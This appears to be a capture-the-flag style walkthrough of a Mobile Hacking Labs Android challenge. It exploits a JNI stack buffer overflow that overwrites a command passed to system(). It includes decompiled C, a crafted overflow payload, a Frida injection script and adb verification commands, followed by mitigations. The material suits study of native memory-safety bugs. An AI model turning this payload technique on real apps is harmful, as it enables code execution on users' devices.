---
title: "Note Keeper - Mobile Hacking Labs (Native Stack Buffer Overflow → RCE)"
published: 2026-01-15
description: "A full walkthrough of the Mobile Hacking Labs Note Keeper challenge: a JNI parse() function copies the note title into a 100-byte stack buffer with no bounds check, overflowing into the adjacent command buffer that is passed to system() - so a long, crafted title rewrites the shell command and gives RCE in the app process."
image: "/img/certs/mhl/note-keeper.jpg"
tags: [android, mobile-hacking-lab, mhl, buffer-overflow, native, jni, ghidra, frida, rce, reverse-engineering]
category: "mobile"
chain: ["Native parse() JNI", "Stack buffer overflow", "Command buffer corrupted", "system() RCE"]
draft: false
---

## The challenge

Note Keeper is a Mobile Hacking Labs challenge. The target app is `com.mobilehackinglab.notekeeper`, a trivial note-taking app - you type a title, it saves a note. The interesting part is that the title is processed in **native code**, and that native function has a classic memory-safety bug: a **stack buffer overflow** sitting right next to a buffer that gets handed to `system()`. Overflow the first into the second and you control the command that runs - **remote code execution** inside the app.

Tools: **jadx-gui** to find the native entry point, **Ghidra** to read the native function, and **Frida** to deliver the overflow.

## Finding the native entry point

Open the APK in **jadx-gui**. `MainActivity` declares a `native` method, `parse(String)`, implemented in `libnotekeeper.so`. Native code means the real logic is in the `.so`, so we pull `libnotekeeper.so` out of the APK and open it in **Ghidra**, looking for the JNI export:

```text
Java_com_mobilehackinglab_notekeeper_MainActivity_parse
```

## Reading the native function in Ghidra

The decompiled function tells the whole story. There are two stack buffers next to each other - a 100-byte input buffer and a 500-byte command buffer pre-filled with a logging command - and the title is copied into the small one with **no bounds check**, after which the command buffer is executed with `system()`:

```c
undefined8
Java_com_mobilehackinglab_notekeeper_MainActivity_parse(_JNIEnv *env, undefined8 obj, _jstring *input)
{
  char local_2a4 [100];     // <-- input buffer (100 bytes)
  char acStack_240 [500];   // <-- command buffer (500 bytes), adjacent on the stack
  ...
  local_48 = _JNIEnv::GetStringChars(env, input, 0);
  local_4c = _JNIEnv::GetStringLength(env, input);          // attacker-controlled length
  memcpy(acStack_240, "Log \"Note added at $(date)\"", 500); // default command

  local_2a4[0] = FUN_00100bf4(*local_48 & 0xff);
  for (local_2a8 = 1; local_2a8 < local_4c; local_2a8++) {
    local_2a4[local_2a8] = (char)local_48[local_2a8];        // <-- UNBOUNDED copy into 100 bytes
  }
  system(acStack_240);                                       // <-- runs AFTER the copy
  ...
}
```

Two facts make this exploitable:

1. The copy loop runs for `local_4c` (the title length) iterations into `local_2a4[100]` with **no `local_4c <= 100` check**. A title longer than 100 characters overflows `local_2a4` into adjacent stack memory - including `acStack_240`.
2. `system(acStack_240)` executes **after** the copy, so whatever we overwrite `acStack_240` with becomes the command that runs.

## The vulnerability

- `parse()` copies the attacker-controlled title into a **100-byte stack buffer with no bounds check** - a textbook stack overflow.
- The adjacent **command buffer** is passed to `system()`, and it is overwritten by the overflow.
- So a sufficiently long, crafted title **rewrites the shell command** and runs it as the app → RCE in the app process.

## Building the overflow payload

We send a title long enough to fill the 100-byte buffer and spill into the command buffer, then place our shell command there. The payload is 100+ bytes of padding followed by `;` to terminate whatever precedes it and our command, closed with `#` to comment out the trailing bytes:

```text
"Test" x 100  +  "; ls /data/data/com.mobilehackinglab.notekeeper > .../ls.txt; #"
```

## Delivering it with Frida

Rather than fight the UI's input length limits, we inject the payload straight into `parse()` at runtime with Frida - the cleanest way to prove the native bug:

```javascript
Java.perform(function () {
  var MainActivity = Java.use("com.mobilehackinglab.notekeeper.MainActivity");
  var JString = Java.use("java.lang.String");

  MainActivity.parse.implementation = function (str) {
    var payload = JString.$new(
      "Test".repeat(100) +
      "; ls /data/data/com.mobilehackinglab.notekeeper > " +
      "/data/data/com.mobilehackinglab.notekeeper/ls.txt; #"
    );
    console.log("[*] Injecting overflow payload");
    return this.parse(payload);   // overflow -> system() runs our command
  };
});
```

```bash
frida -U -f com.mobilehackinglab.notekeeper -l notekeeper.js --no-pause
# then add a note in the app so parse() is called
```

## Verifying RCE

The overflow rewrites the command buffer, so `system()` runs our `ls … > ls.txt`. Check the artifact in the app's private directory:

```bash
adb shell ls -l /data/data/com.mobilehackinglab.notekeeper/ls.txt
adb pull /data/data/com.mobilehackinglab.notekeeper/ls.txt
```

`ls.txt` exists and contains the directory listing - command execution confirmed inside the app sandbox. Any command can replace `ls`; on a weakly configured or rooted device this can reach well beyond the app.

## Mitigations

- **Bounds-check every copy.** The loop must stop at the buffer size (`min(len, sizeof(local_2a4) - 1)`); use safe copy routines and validate `GetStringLength` before copying.
- **Never pass a stack buffer to `system()`**, and never build shell commands from user input - use `exec`-family calls with fixed arguments, or avoid shelling out entirely.
- **Enable native hardening** - stack canaries (`-fstack-protector-strong`), FORTIFY_SOURCE, and non-executable stack - so an overflow is caught rather than silently corrupting adjacent buffers.
